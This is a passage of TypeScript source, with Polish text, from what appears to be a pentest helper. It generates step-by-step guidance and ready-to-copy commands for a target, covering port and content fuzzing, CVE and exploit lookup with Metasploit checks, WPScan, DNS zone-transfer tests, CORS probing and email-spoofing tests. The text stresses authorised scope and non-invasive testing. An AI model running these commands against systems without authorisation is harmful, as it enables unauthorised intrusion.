      tools: `curl -skI ${origin}/[ścieżka] · curl -sk ${origin}/[ścieżka] | head -c 500 · ffuf -u ${origin}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200 -t 10 -rate 10`,
      burp: "Repeater: GET na potwierdzoną ścieżkę, zapisz status i nagłówki; HTTP history → filtr po nazwie pliku; sprawdź, czy inne ścieżki z tej samej rodziny (np. .env.bak, .git/config) odpowiadają.",
      proof: "zredagowany fragment odpowiedzi + status/nagłówki + data; potwierdzenie, że dostęp był bez uwierzytelnienia.",
    };
  } else if (/subdomain takeover|kev|cisa kev|krytycznej ocenie|cvss ≥ 9|cve/.test(t)) {
    const high = /kev|cvss ≥ 9|krytyczn/.test(t);
    g = {
      meaning: high
        ? "Podatność aktywnie wykorzystywana lub o krytycznym wpływie (RCE/obejście uwierzytelnienia/odczyt danych) — okno reakcji jest krótkie, liczy się potwierdzenie ekspozycji i wersji."
        : "Dopasowanie CVE do wykrytej technologii/wersji to hipoteza — trzeba potwierdzić wersję i realną podatność, zanim uzna się ją za finding.",
      steps: "1) Potwierdź wersję drugim źródłem (nmap -sV, whatweb, plik changelog/readme, nagłówek). 2) Pobierz PoC z sekcji CVE/Priorytety (⤓) albo znajdź przez searchsploit/Exploit-DB. 3) Przeczytaj kod PoC i sprawdź, czy dotyczy dokładnie tej wersji. 4) Wykonaj nieinwazyjny check (msf check/nuclei) w labie lub na kopii; na produkcji jedno żądanie 1:1 w Repeaterze. 5) Zapisz żądanie, odpowiedź, czas i wniosek.",
      tools: `searchsploit [CVE] · msfconsole: search cve:${(f.cveDetails?.[0]?.id ? cveNumber(f.cveDetails[0].id) : "rrrr-nnnn")} ; use [moduł] ; set RHOSTS ${host} ; check · nuclei -u ${origin}/ -id [cve-id] -rl 10 · nmap -sV -Pn -p 80,443 ${host}`,
      burp: "Proxy → HTTP history znajdź żądanie do podatnej aplikacji → Repeater; wstrzyknij payload z PoC w parametr/nagłówek, porównaj odpowiedź i czas z bazową; przy blind użyj Collaboratora (lub interactsh-client). Intruder tylko na parametrze z PoC i z małą listą.",
      proof: "banner/plik potwierdzający wersję + żądanie i odpowiedź z Repeatera (lub wynik check= vulnerable) + opis wpływu; pełny exploit tylko na kopii/labie.",
    };
  } else if (/end-of-life|po eol|eol/.test(t)) {
    g = {
      meaning: "Komponent po End-of-Life nie dostaje poprawek bezpieczeństwa — znane CVE zostają otwarte na zawsze, a nowe błędy nie będą naprawiane.",
      steps: "1) Potwierdź wersję (baner/plik). 2) Sprawdź endoflife.date i NVD/CVE dla tej gałęzi. 3) Oceń ekspozycję sieciową i czy komponent da się odizolować. 4) Zaplanuj migrację; do czasu wdrożenia traktuj jako wektor o wysokim priorytecie i testuj nieinwazyjnie.",
      tools: `whatweb -a 3 ${origin}/ · nmap -sV -Pn -p 80,443 ${host} · searchsploit [nazwa] [wersja] · curl -skIL ${origin}/`,
      burp: "Oznacz żądania do komponentu kolorem (Highlight) w HTTP history; Repeater na wersję i nagłówki; Intruder tylko po potwierdzeniu konkretnej wersji z PoC.",
      proof: "potwierdzona wersja z bannera/pliku + data EOL + rekomendacja migracji/ograniczenia dostępu.",
    };
  } else if (/wordpress|wtyczk|motyw|wpscan/.test(t)) {
    g = {
      meaning: "Nieaktualne wtyczki/motywy WordPress to najczęstszy wektor wejścia (RCE, upload, SQLi, XSS) — wersja z ?ver= bywa manipulowana, więc trzeba ją potwierdzić plikiem.",
      steps: "1) Potwierdź wersję rdzenia (/wp-includes/version.php, /readme.html) i komponentów (readme.txt, pliki wtyczki). 2) Sprawdź CVE w WPScan/NVD dla dokładnej wersji. 3) Pobierz PoC i sprawdź, czy endpoint jest osiągalny. 4) Testuj nieinwazyjnie w Repeaterze (bez uploadu webshella na produkcji).",
      tools: `wpscan --url ${origin}/ --enumerate vp,vt,u --plugins-detection mixed --api-token [TOKEN] -o wpscan.txt · curl -sk ${origin}/wp-json/wp/v2/users · searchsploit [wtyczka] [wersja]`,
      burp: "Repeater/Intruder na ?ver= (mała lista wersji), /wp-json/, /xmlrpc.php; sprawdź ujawnianie użytkowników i enumerację; payloady tylko z PoC dopasowanego do wersji.",
      proof: "wersja komponentu z pliku/nagłówka + CVE/PoC dla tej wersji + żądanie/odpowiedź z Repeatera (lub raport WPScan).",
    };
  } else if (/port|usług|uslug|baz|cache|docker|kubernetes|rdp|ssh|smb|smtp|dnsbl/.test(t) && /port|usług|uslug|baz|cache|docker|kubernetes|rdp|ssh|smb|smtp/.test(t)) {
    g = {
      meaning: "Otwarty port to realna powierzchnia ataku — zależy od usługi i wersji: anonimowy dostęp do bazy/API, domyślne dane logowania, stara wersja z CVE albo zdalny dostęp bez MFA.",
      steps: "1) Potwierdź usługę i wersję (nmap -sV -Pn -p [porty]). 2) Sprawdź, czy wymaga uwierzytelnienia — tylko bezpiecznym odczytem (banner, PING/INFO, GET /version), bez brute-force. 3) Dla HTTP przechwyć żądanie w Burp; dla pozostałych zapisz banner. 4) Jeśli dostęp anonimowy — zgłoś jako krytyczny i nie pobieraj danych. 5) Porównaj wersję z CVE/EOL.",
      tools: `nmap -sV -Pn -p ${(f.openPorts || []).slice(0, 20).join(",") || "80,443"} ${host} · ssh-audit ${host} · testssl.sh --full ${host}:443 · curl -sk http://${host}:[port]/`,
      burp: "Dla portów HTTP: Repeater GET /, /version, /metrics, /api bez uwierzytelnienia; dla pozostałych usług Burp służy do zapisu żądań HTTP powiązanych z usługą (jeśli jest webowy front).",
      proof: "banner/wersja z nmap -sV + odpowiedź usługi bez uwierzytelnienia (status + zredagowane body) lub potwierdzenie wymogu uwierzytelnienia.",
    };
  } else if (/cors/.test(t)) {
    g = {
      meaning: "Źle skonfigurowany CORS (odbicie obcego Origin z credentials) pozwala stronie atakującej czytać odpowiedzi API w kontekście zalogowanej ofiary.",
      steps: `1) Wyślij żądanie z Origin: https://evil.example oraz Origin: null. 2) Sprawdź Access-Control-Allow-Origin i Access-Control-Allow-Credentials. 3) Powtórz na endpointach API z JS. 4) Potwierdź, że odpowiedź zawiera dane ofiary.`,
      tools: `curl -skI -H 'Origin: https://evil.example' ${origin}/ · curl -skI -H 'Origin: null' ${origin}/`,
      burp: "Repeater: dodaj/zmień Origin, porównaj ACAO/ACAC z odpowiedzią bazową; Logger++ filtruj po Access-Control-Allow-Origin.",
      proof: "odpowiedź z ACAO odbijającym obcy Origin i ACAC: true + przykład danych, które przeglądarka ofiary mogłaby odczytać.",
    };
  } else if (/cookie|sesj|session|jwt|token/.test(t)) {
    g = {
      meaning: "Słabe flagi cookies lub tokeny sesji ułatwiają kradzież sesji (XSS/MITM), CSRF albo session fixation; brak rotacji po logowaniu zwiększa ryzyko przejęcia konta.",
      steps: "1) Przechwyć logowanie i porównaj Set-Cookie przed/po oraz po wylogowaniu. 2) Sprawdź Secure, HttpOnly, SameSite, Path, Domain i prefiksy. 3) Oceń losowość tokenu (Sequencer) i rotację. 4) Jeśli to JWT — sprawdź alg, podpis, wygasanie i role (jwt_tool/JWT Editor).",
      tools: `curl -skI ${origin}/ | grep -i set-cookie · jwt_tool [JWT] -T`,
      burp: "Intercept logowania + HTTP history; Sequencer dla tokenu; JWT Editor do modyfikacji claims; Repeater z usuniętym/zmienionym cookie.",
      proof: "para Set-Cookie (przed/po) z oceną flag oraz zaakceptowany zmodyfikowany token/cookie pokazujący obejście kontroli.",
    };
  } else if (/formularz|csrf/.test(t)) {
    g = {
      meaning: "Formularze ujawniają wejścia aplikacji: logowanie bez CSRF, hasło w GET/query, action na HTTP albo brak walidacji po stronie serwera.",
      steps: "1) Przechwyć wysyłkę formularza w Burp. 2) Sprawdź metodę, HTTPS, token CSRF/Origin/Referer i czy token jest rotowany. 3) Usuń token/zmień Origin w Repeaterze — jeśli akcja przechodzi, to CSRF. 4) Sprawdź komunikaty błędów pod enumerację kont i limit prób.",
      tools: `curl -skI ${origin}/ · katana -u ${origin}/ -js-crawl -depth 2 -o katana.txt`,
      burp: "Proxy → Intercept wysyłki formularza; Repeater z usuniętym tokenem CSRF; porównaj odpowiedź z poprawnym żądaniem.",
      proof: "żądanie bez tokenu CSRF zaakceptowane (zmiana stanu) albo dowód wysyłki hasła nieszyfrowanym kanałem; zrzut odpowiedzi.",
    };
  } else if (/sekret|token|source map|source mapy|bibliotek|js|endpoint|parametr|frontend/.test(t)) {
    g = {
      meaning: "Kod frontendu, source mapy i parametry ujawniają wewnętrzne API, klucze, logikę biznesową i ukryte wejścia — to mapa dla dalszych testów autoryzacji i wstrzyknięć.",
      steps: "1) Pobierz pliki JS/source mapy (HTTP history/Burp Site map) i przeszukaj pod endpointy, parametry i sekrety (gitleaks/trufflehog). 2) Zbuduj listę endpointów i parametrów. 3) Dla każdego endpointu sprawdź autoryzację (Autorize: sesja A vs B). 4) Dla parametrów wykonaj ukierunkowane testy (XSS dalfox, SQLi sqlmap, SSRF Collaborator/interactsh) — po jednym wektorze naraz. 5) Biblioteki porównaj z Retire.js/NVD/OSV.",
      tools: `katana -u ${origin}/ -js-crawl -depth 2 -concurrency 5 -rate-limit 10 -o katana.txt · gitleaks detect --source ./app-js --redact -v · retire --jspath ./app-js --outputformat json`,
      burp: "Site map + HTTP history; Autorize z tokenem sesji B; Param Miner dla ukrytych parametrów; Repeater do potwierdzenia każdego trafienia.",
      proof: "lista endpointów/parametrów + odpowiedź pokazująca brak autoryzacji lub wykonanie payloadu; sekrety tylko zredagowane + plan rotacji.",
    };
  } else if (/spoofing|spf|dmarc|dkim|caa|certyfikat|poczta|e-mail|dnssec/.test(t)) {
    g = {
      meaning: "Błędy konfiguracji poczty i DNS pozwalają podszyć się pod domenę (phishing), wystawić nieautoryzowany certyfikat albo utrudniają weryfikację własności domeny.",
      steps: `1) Potwierdź rekordy: dig TXT ${base}, dig TXT _dmarc.${base}, dig CAA ${base}, dig DS ${base}. 2) Sprawdź politykę SPF (limit 10 lookupów, -all) i DMARC (p/quarantine/reject, sp, t=y). 3) CAA/DNSSEC porównaj z delegacją u rejestratora. 4) Test wysyłki podszytej wiadomości tylko w RoE do własnej skrzynki.`,
      tools: `dig +short TXT ${base} · dig +short TXT _dmarc.${base} · dig +short CAA ${base} · dig +dnssec ${base} SOA · swaks --to [test] --from spoof@${base} --server [mx]`,
      burp: "Burp nie testuje poczty — użyj Collaboratora/interactsh do weryfikacji callbacków, a rekordy DNS udokumentuj jako dowód konfiguracji.",
      proof: "zapisane rekordy DNS/TXT + analiza polityki; test dostarczenia tylko w uzgodnionym RoE z wynikiem (spam/quarantine/reject).",
    };
  } else if (/cve dopasowane do aplikacji|cpe\/wersj|wersje aplikacji|exploit matrix|playbook exploit/.test(t)) {
    g = {
      meaning: "Aplikacja i wersja z fingerprintu zostały powiązane z CVE — to najbardziej konkretny trop do eksploatacji, ale wymaga potwierdzenia wersji i dopasowania PoC.",
      steps: "1) Potwierdź wersję drugim źródłem. 2) Wybierz PoC dopasowany do wersji (⤓ lub searchsploit). 3) Przeczytaj kod i sprawdź wymagania (uwierzytelnienie, endpoint, parametr). 4) Wykonaj check/1:1 w Repeaterze; pełny exploit najpierw na kopii/labie. 5) Zapisz dowód i wpływ.",
      tools: `searchsploit [aplikacja] [wersja] · msfconsole: search cve:[rrrr-nnnn] · nuclei -u ${origin}/ -id [cve-id] -rl 10`,
      burp: "Repeater 1:1 z payloadem; wcześniej w HTTP history potwierdź nagłówek/plik wersji; porównaj odpowiedź bazową i po payloadzie.",
      proof: "wersja z bannera/pliku + żądanie/odpowiedź (lub check= vulnerable) + opis osiągniętego efektu w labie/stagingu.",
    };
  } else if (/bgp|rpki|moas|prefiks|routing|asn/.test(t)) {
    g = {
      meaning: "Anomalie routingu (niezgodny RPKI/ROA, MOAS, zmiany originu) mogą wskazywać błąd konfiguracji, multi-homing albo próbę przejęcia prefiksu — to kontekst infrastruktury, nie dowód podatności aplikacji.",
      steps: "1) Porównaj ogłoszenia w looking glass z historią RIS/BGP. 2) Sprawdź ROA/ASN i maxLength. 3) Skoreluj z czasem zmian w CT/DNS. 4) Zgłoś operatorowi, jeśli prefiks nie jest ogłaszany zgodnie z planem.",
      tools: `whois -h whois.radb.net ${f.ip || host} · dig +short A ${host}`,
      burp: "Burp nie dotyczy routingu — wykorzystaj ustalenia do zrozumienia zasięgu (CDN vs origin) i doboru hostów w Scope.",
      proof: "zrzut historii BGP/RPKI z datami + wniosek o planowanej zmianie lub incydencie.",
    };
  } else if (/subdomen|rekon|wayback|historyczn|inwentarz/.test(t)) {
    g = {
      meaning: "Szerszy inwentarz hostów i historycznych URL-i ujawnia zapomniane panele, staging, backupy i stare endpointy, które często nie mają aktualnych zabezpieczeń.",
      steps: "1) Uzupełnij subdomeny (subfinder/amass/CT) i sprawdź żywotność (httpx). 2) Historyczne URL-e pobierz z waybackurls/gau i przefiltruj pod parametry/pliki. 3) Nowe hosty dodaj do Scope Burpa (tylko w RoE). 4) Dla każdego żywego hosta zrób szybki fingerprint i porównaj z produkcją.",
      tools: `subfinder -d ${base} -silent | httpx -silent -status-code -title -tech-detect · waybackurls ${base} | head -200 · gau ${base} --threads 2`,
      burp: "Target → Scope → Add dla nowych hostów; Site map + HTTP history; Repeater dla starych endpointów (status 200/401/403).",
      proof: "lista nowych hostów/URL-i z kodem odpowiedzi i potwierdzeniem, że należą do celu (w RoE).",
    };
  } else {
    g = {
      meaning: "Sygnał z danych pasywnych wskazuje obszar do ręcznej weryfikacji — sam w sobie nie jest dowodem podatności, ale zawęża zakres testu.",
      steps: "1) Potwierdź obserwację komendą z opisu/Attack surface. 2) Sprawdź, czy zasób należy do celu i jest osiągalny. 3) Przeprowadź test nieinwazyjny (banner, Repeater 1:1, check), zapisz wynik. 4) Dopiero przy potwierdzeniu wykonaj głębszy test w labie/stagingu w RoE.",
      tools: `nmap -sV -Pn -p ${(f.openPorts || []).slice(0, 10).join(",") || "80,443"} ${host} · curl -skI ${origin}/ · whatweb ${origin}/`,
      burp: "HTTP history → znajdź powiązane żądanie → Repeater; porównaj odpowiedź bazową i po modyfikacji; zapisz dowód.",
      proof: "żądanie + odpowiedź (status, nagłówki, czas) lub banner/plik potwierdzający obserwację, z datą i komendą.",
    };
  }
  return `\n🧪 Dla pentestera — co to znaczy: ${g.meaning}\n   Krok po kroku: ${g.steps}\n   Narzędzia / komendy: ${g.tools}\n   Burp Suite: ${g.burp}\n   Dowód: ${g.proof}`;
}
/** Kompaktowa lista narzędzi Kali pasujących do sygnałów celu (skrót w Priorytetach; pełny opis+komendy w Attack surface). */
function kaliQuickTools(f: Facts): string {
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""}`.toLowerCase();
  const has = (re: RegExp) => re.test(stack);
  const hasPort = (...ps: number[]) => (f.openPorts || []).some(p => ps.includes(p));
  const out: string[] = [
    "nmap (wersje/usługi, NSE) — potwierdź porty i wersje przed testem",
    "whatweb + curl (fingerprint, nagłówki, przekierowania) — walidacja karty HTTP",
    "Burp Suite (Scope → HTTP history → Repeater 1:1 → Autorize/Param Miner/Collaborator) — główny warsztat web",
    "dig/dnsx (A/AAAA/MX/TXT/CAA/AXFR) — DNS, takeover, poczta",
    "subfinder + httpx / amass (subdomeny) — uzupełnienie CT/OSINT",
    "searchsploit + msfconsole (PoC, check) — dopasowanie exploitów do wersji/CVE",
    "nuclei (szablony CVE/exposure, -rl 10) — nieinwazyjny check",
    "testssl.sh / sslscan / openssl — TLS i certyfikaty",
    "waybackurls / gau — historyczne URL-e i parametry",
    "ffuf / dirsearch / feroxbuster + katana — treść i endpointy (mały rate, w RoE)",
    "interactsh-client — blind SSRF/XXE/RCE (odpowiednik Collaboratora)",
  ];
  const cond: string[] = [];
  if (f.pageInfo?.endpoints?.length || f.pageInfo?.params?.length || f.pageInfo?.forms) cond.push("sqlmap / dalfox / commix / arjun (parametry i endpointy — tylko w RoE, ostrożne ustawienia)");
  if (has(/wordpress|woocommerce/) || f.wpChecks?.length) cond.push("WPScan (wtyczki/motywy/użytkownicy)");
  if (has(/drupal|joomla|magento/)) cond.push("droopescan (CMS)");
  if (has(/graphql/) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) cond.push("InQL / graphql-cop (schemat i autoryzacja GraphQL)");
  if (f.htmlSecrets?.some(s => /eyJ|jwt/i.test(s)) || /jwt|oauth/.test(stack)) cond.push("jwt_tool (alg=none, słaby sekret, claims)");
  if (f.htmlSecrets?.length || f.pageInfo?.sourceMaps?.length || f.pageInfo?.jsFiles?.length) cond.push("gitleaks / trufflehog (sekrety w JS i source mapach)");
  if (f.pageInfo?.jsLibraries?.length || (f.pageInfo?.assets || []).some(a => /\.js(\?|$)/i.test(a))) cond.push("retire.js (stare biblioteki JS)");
  if (hasPort(22)) cond.push("ssh-audit (algorytmy SSH)");
  if (hasPort(445, 139)) cond.push("smbclient / enum4linux-ng / netexec (SMB anonimowo)");
  if (hasPort(389, 636, 3268, 3269)) cond.push("ldapsearch (LDAP rootDSE)");
  if (hasPort(5985, 5986)) cond.push("evil-winrm (tylko konta testowe w RoE)");
  if (hasPort(21, 22, 23, 25, 110, 143, 3389, 5900) || f.openAdminPanels?.length) cond.push("hydra (WYŁĄCZNIE z pisemną zgodą i kontami testowymi — bez brute-force na produkcji)");
  if (hasPort(3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474)) cond.push("klienty baz (mysql/psql/redis-cli/mongosh/curl) — tylko odczyt wersji/statusu, bez pobierania danych");
  if (hasPort(2375, 2376, 6443, 10250)) cond.push("kubectl / kube-hunter / curl Docker API (anonimowy dostęp read-only)");
  return `${out.join(" · ")}${cond.length ? `\n+ dopasowane do sygnałów: ${cond.join(" · ")}` : ""}\nPełne karty narzędzi z komendami „Kopiuj”, opisem wyniku, dowodem i zasadami RoE: karta „🗺️ Attack surface — dla pentestera” → sekcja „🧰 Arsenał Kali Linux”.`;
}
/** Arsenał Kali Linux dla konkretnego celu: zawsze pełny (baseline + narzędzia warunkowe), z komendami do skopiowania, opisem wyniku, dowodem i RoE. */
function kaliArsenalHtml(f: Facts): string {
  const host = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "[cel]");
  const base = f.baseDomain || f.hostname || "[domena]";
  let origin = `https://${host}`;
  try { if (f.httpFinalUrl) origin = new URL(f.httpFinalUrl).origin; } catch {}
  const isHttps = origin.startsWith("https");
  const ports = (f.openPorts || []).slice().sort((a, b) => a - b);
  const portsCsv = ports.join(",");
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""} ${f.pageInfo?.generator || ""}`.toLowerCase();
  const has = (re: RegExp) => re.test(stack);
  const hasPort = (...ps: number[]) => ports.some(p => ps.includes(p));
  const web = Boolean(f.httpFinalUrl || f.webUrls?.length || f.httpTitle || f.serverHeader || f.poweredBy || f.httpHeaders || f.technologies?.length);
  const versioned = uniq((f.technologies || []).filter(t => t.name && t.version).map(t => `${t.name} ${t.version}`));
  const cveIds = uniq([
    ...(f.cveDetails || []).map(c => c.id.toUpperCase()),
    ...(f.kevCves || []).map(x => x.toUpperCase()),
  ]).filter(id => /^CVE-\d{4}-\d+$/.test(id));
  const cards: string[] = [];
  const tool = (name: string, does: string, why: string, cmd: string, read: string, proof: string, roe?: string) => {
    const lines = cmd.split("\n").map(c => c.trim()).filter(Boolean);
    const copy = lines.map(c => `<span class="cmd-wrap"><code>${esc(c)}</code><button type="button" class="cmd-copy" data-cmd="${esc(c)}">Kopiuj</button></span>`).join("<br>");
    cards.push(
      `<b>🔧 ${esc(name)}</b> — <b>co robi:</b> ${esc(does)}<br>` +
      `🎯 <b>po co dla tego celu:</b> ${esc(why)}<br>` +
      `⌨️ ${copy}<br>` +
      `📖 <b>jak czytać wynik:</b> ${esc(read)}<br>` +
      `📄 <b>dowód:</b> ${esc(proof)}` +
      (roe ? `<br>⚠️ <b>RoE / tempo:</b> ${esc(roe)}` : ""),
    );
  };

  // --- BASELINE (zawsze obecny) ---
  tool(
    "nmap",
    "skan portów, rozpoznanie usług i wersji (-sV), domyślne skrypty NSE (-sC) oraz zapis wyniku.",
    `potwierdza pasywny fingerprint celu ${host} (porty z danych: ${portsCsv || "brak — sprawdź standardowe"}) zanim cokolwiek zexploitujesz; rozbieżność wersji z bannera zmienia dalszy plan.`,
    `nmap -sV -sC -Pn -p ${portsCsv || "80,443"} -oN nmap-${host}.txt ${host}\nnmap -sV -Pn -p ${portsCsv || "80,443"} --script http-title,http-headers,ssl-cert ${host}`,
    "-sV pokazuje wersję z bannera (np. Apache httpd 2.4.49); -sC uruchamia bezpieczne skrypty domyślne; stan open/closed/filtered mówi o firewallu. Porównaj wersje z kartą technologii — jeśli się różnią, potwierdź plikiem readme/changelog.",
    "plik nmap-*.txt z outputem -sV/-sC (banner i wersja per port) — załącz do raportu jako dowód wersji.",
    "nmap -sV -Pn jest lekki, ale skany pełnego zakresu portów i skrypty --script vuln mogą być głośne — tylko w uzgodnionym zakresie i oknie czasowym.",
  );
  tool(
    "whatweb",
    "fingerprint technologii webowych: CMS, framework, serwer, wersje, nagłówki, cookies, biblioteki JS.",
    `koreluje dane pasywne z żywą odpowiedzią ${origin} (wykryte technologie: ${versioned.slice(0, 6).join(", ") || "brak w fingerprintcie"}) i często ujawnia wersje, których nie było w źródłach pasywnych.`,
    `whatweb -a 3 --color=never ${origin}/ | tee whatweb-${host}.txt`,
    "Wypisuje pary [Technologia, wersja] oraz nagłówki i cookie. Agresja 3 wysyła dodatkowe sondy (pliki typowe dla CMS) — jeśli wynik jest sprzeczny z nagłówkiem, potwierdź ręcznie w curl/Repeaterze.",
    "output whatweb (z wersjami) + porównanie z nagłówkami z Burpa.",
    "Poziom agresji 3 wysyła dodatkowe żądania — używaj tylko w RoE; na produkcji preferuj -a 1.",
  );
  tool(
    "curl",
    "surowe żądania HTTP/HTTPS: nagłówki, przekierowania, metody, cookies, TLS, zapis do pliku.",
    `szybko potwierdza dane karty HTTP dla ${origin} (Server: ${f.serverHeader || "?"}${f.poweredBy ? `, X-Powered-By: ${f.poweredBy}` : ""}, nagłówki bezpieczeństwa ${f.securityScore !== undefined ? `${f.securityScore}%` : "?"}, przekierowania i cookies).`,
    `curl -skI ${origin}/\ncurl -skL -D - -o /dev/null ${origin}/\ncurl -sk -X OPTIONS -i ${origin}/`,
    "Pierwsze żądanie: status i nagłówki (HSTS, CSP, X-Frame-Options, Set-Cookie, Location). Drugie: pełny łańcuch przekierowań i finalny URL. Trzecie: nagłówek Allow z metodami HTTP — porównaj z kartą metod.",
    "zapisane nagłówki (curl -D headers.txt) i statusy; porównanie z kartą nagłówków HTTP / bezpieczeństwa.",
    "OPTIONS/TRACE i modyfikujące metody (PUT/DELETE) tylko w RoE; nie fuzzuj bez limitu.",
  );
  tool(
    "Burp Suite (Community/Pro)",
    "proxy przechwytujące i kompletny warsztat web: Scope, HTTP history, Repeater 1:1, Intruder, Scanner (Pro), Collaborator, Decoder, Logger++, BApps (Autorize, Param Miner, InQL, JWT Editor, Turbo Intruder, WPScan).",
    `główne narzędzie do manualnej weryfikacji ustaleń na ${origin}: mapowanie aplikacji, test autoryzacji (sesja A vs B), powtórka payloadów z PoC z sekcji CVE, zbieranie dowodów.`,
    `export HTTP_PROXY=http://127.0.0.1:8080 HTTPS_PROXY=http://127.0.0.1:8080\ncurl -sk -x http://127.0.0.1:8080 ${origin}/\n# Burp: Target → Scope → Add ${origin}; Proxy → HTTP history; Repeater (Ctrl+R); BApps → Autorize / Param Miner / InQL`,
    "HTTP history: filtruj po statusie/rozmiarze/MIME, szukaj parametrów i tokenów. Repeater: porównuj odpowiedź bazową i po payloadzie (status, długość, czas). Collaborator: callback DNS/HTTP potwierdza blind SSRF/XXE/RCE. Autorize: kolor czerwony = brak autoryzacji przy sesji B. Logger++: pełny zapis żądań do dowodu.",
    "Save items / eksport żądań i odpowiedzi z Repeatera; zrzut callbacku Collaboratora; wynik Autorize z porównaniem sesji A/B.",
    "Scope tylko na cel (i hosty z RoE). Intruder z małą listą, bez brute-force; Scanner Pro tylko w oknie RoE; nie wysyłaj destrukcyjnych payloadów na produkcję.",
  );
  tool(
    "subfinder + httpx",
    "subfinder zbiera subdomeny z pasywnych źródeł (CT, DNS, API), httpx sprawdza żywotność, status, tytuł, technologie i TLS.",
    `uzupełnia dane CT/OSINT dla ${base} (w sesji: ${f.subdomainCount ?? f.discoveredSubdomains?.length ?? 0} subdomen / ${f.discoveredSubdomains?.length ?? 0} nazw) i znajduje staging, panele oraz hosty spoza głównego zakresu.`,
    `subfinder -d ${base} -silent | tee subs-${base}.txt\nhttpx -l subs-${base}.txt -silent -status-code -title -tech-detect -o live-${base}.txt`,
    "Żywe hosty z kodem HTTP, tytułem i technologią; 200/401/403 w scope to nowe cele do mapowania; porównaj z listą CT/subdomen z kart. Hosty poza zakresem RoE pomiń.",
    "pliki subs-*.txt i live-*.txt + żądanie z Burpa dla każdego nowego żywego hosta.",
    "Zapytania DNS/HTTP są aktywne — uruchamiaj tylko dla domen w uzgodnionym zakresie i z rozsądnym tempem.",
  );
  tool(
    "amass",
    "enumeracja subdomen i mapowanie relacji (ASN, whois, passive DNS) w trybie passive/active.",
    `głębszy rekonesans dla ${base} niż samo CT; ujawnia zapomniane hosty dev/staging oraz relacje sieciowe (AS${f.asn ? asnNumber(f.asn) : "?"}).`,
    `amass enum -passive -d ${base} -o amass-${base}.txt`,
    "Nowe nazwy hostów, których nie ma w CT/subfinderze — potencjalne środowiska nieprodukcyjne. Tryb passive korzysta z publicznych źródeł; active wysyła zapytania DNS (w RoE).",
    "amass-*.txt + weryfikacja żywotności httpx/dig dla nowych hostów.",
    "Domyślnie używaj -passive; tryby active/intel tylko w RoE (mogą być głośne).",
  );
  tool(
    "dig / dnsx",
    "zapytania DNS: A/AAAA/CNAME/MX/TXT/NS/CAA/SOA, weryfikacja SPF/DMARC, AXFR, masowe sprawdzanie rekordów przez dnsx.",
    `weryfikuje rekordy z karty DNS dla ${base} (NS: ${f.nameservers?.slice(0, 3).join(", ") || "?"}; MX: ${f.mxRecords?.length || 0}; SPF: ${f.spfPolicy || "brak"}; DMARC: ${f.dmarcPolicy || "brak"}) oraz łańcuchy CNAME pod kątem takeover.`,
    `dig +short A ${host} && dig +short AAAA ${host}\ndig +short CNAME ${host} && dig +short MX ${base}\ndig +short TXT ${base} && dig +short TXT _dmarc.${base}\ndig +short CAA ${base}\ndig @[NS] ${base} AXFR\ndnsx -d ${base} -a -resp -silent`,
    "Porównaj rekordy z kartą DNS (mogły się zmienić). AXFR powinien zwrócić 'Transfer failed'/refused — jeśli zwraca rekordy strefy, to otwarty transfer. CNAME wskazujący nieistniejący zasób = trop takeover. CAA bez issue/issuewild = każdy CA może wystawić cert.",
    "zapisane wyniki dig/dnsx (przekieruj do pliku) + zrzut odpowiedzi AXFR (rekordy albo odmowa).",
    "AXFR i dnsx to aktywne zapytania — tylko w RoE; zapytania DNS są lekkie, ale nie wykonuj AXFR na serwerach spoza zakresu.",
  );
  tool(
    "theHarvester",
    "OSINT: zbiera e-maile, subdomeny, hosty i nazwy organizacji z publicznych źródeł (wyszukiwarki, crt.sh, itp.).",
    `buduje listę kontaktów i dodatkowych hostów dla ${base}${f.htmlEmails?.length ? ` (w HTML znaleziono już ${f.htmlEmails.length} adresów)` : ""}, przydatną do oceny polityki kont i phishingu w RoE.`,
    `theHarvester -d ${base} -b duckduckgo,bing,crtsh -l 200 -f harvester-${base}`,
    "E-maile i subdomeny z poszczególnych źródeł; nowe nazwy hostów dodaj do weryfikacji httpx/dig; adresy e-mail pozwalają ocenić format konta i politykę — nie wysyłaj do nich maili bez zgody.",
    "plik harvester-*.html/json + lista nowych hostów do Scope.",
    "Źródła publiczne (pasywne), ale respektuj limity wyszukiwarek; testy poczty tylko w RoE.",
  );
  tool(
    "katana",
    "crawl aplikacji z analizą JavaScriptu: odkrywa endpointy, parametry, formularze, pliki i źródła.",
    `rozszerza analizę frontendu z sesji (${f.pageInfo?.endpoints?.length || 0} endpointów, ${f.pageInfo?.params?.length || 0} parametrów, ${f.pageInfo?.jsFiles?.length || 0} plików JS) o ścieżki osiągalne tylko przez interakcję z JS.`,
    `katana -u ${origin}/ -js-crawl -depth 2 -concurrency 5 -rate-limit 10 -o katana-${host}.txt`,
    "Lista URL-i, w tym z parametrami i endpointami API; pliki JS do dalszej analizy (gitleaks/retire). Nowe ścieżki dodaj do Site map Burpa i sprawdź autoryzację (Autorize).",
    "katana-*.txt + żądania i odpowiedzi z Burpa dla nowych endpointów.",
    "Aktywne żądania — ograniczaj głębokość i rate; tylko w RoE.",
  );
  tool(
    "ffuf / dirsearch / feroxbuster",
    "odkrywanie ukrytych katalogów, plików, backupów, paneli i endpointów na podstawie słowników (SecLists) z kontrolą tempa.",
    `weryfikuje i rozszerza ujawnione ścieżki dla ${origin}${f.exposures?.length ? ` (w sesji potwierdzono ${f.exposures.length} ekspozycji)` : ""} — szuka .git/.env/backupów, starych katalogów i paneli.`,
    `ffuf -u ${origin}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,403 -t 20 -rate 20 -o ffuf-${host}.json\ndirsearch -u ${origin}/ -e conf,config,bak,sql,zip,env,git,old,log -x 404 --max-rate 10\nferoxbuster -u ${origin}/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -t 10 --rate-limit 20 -o ferox-${host}.txt`,
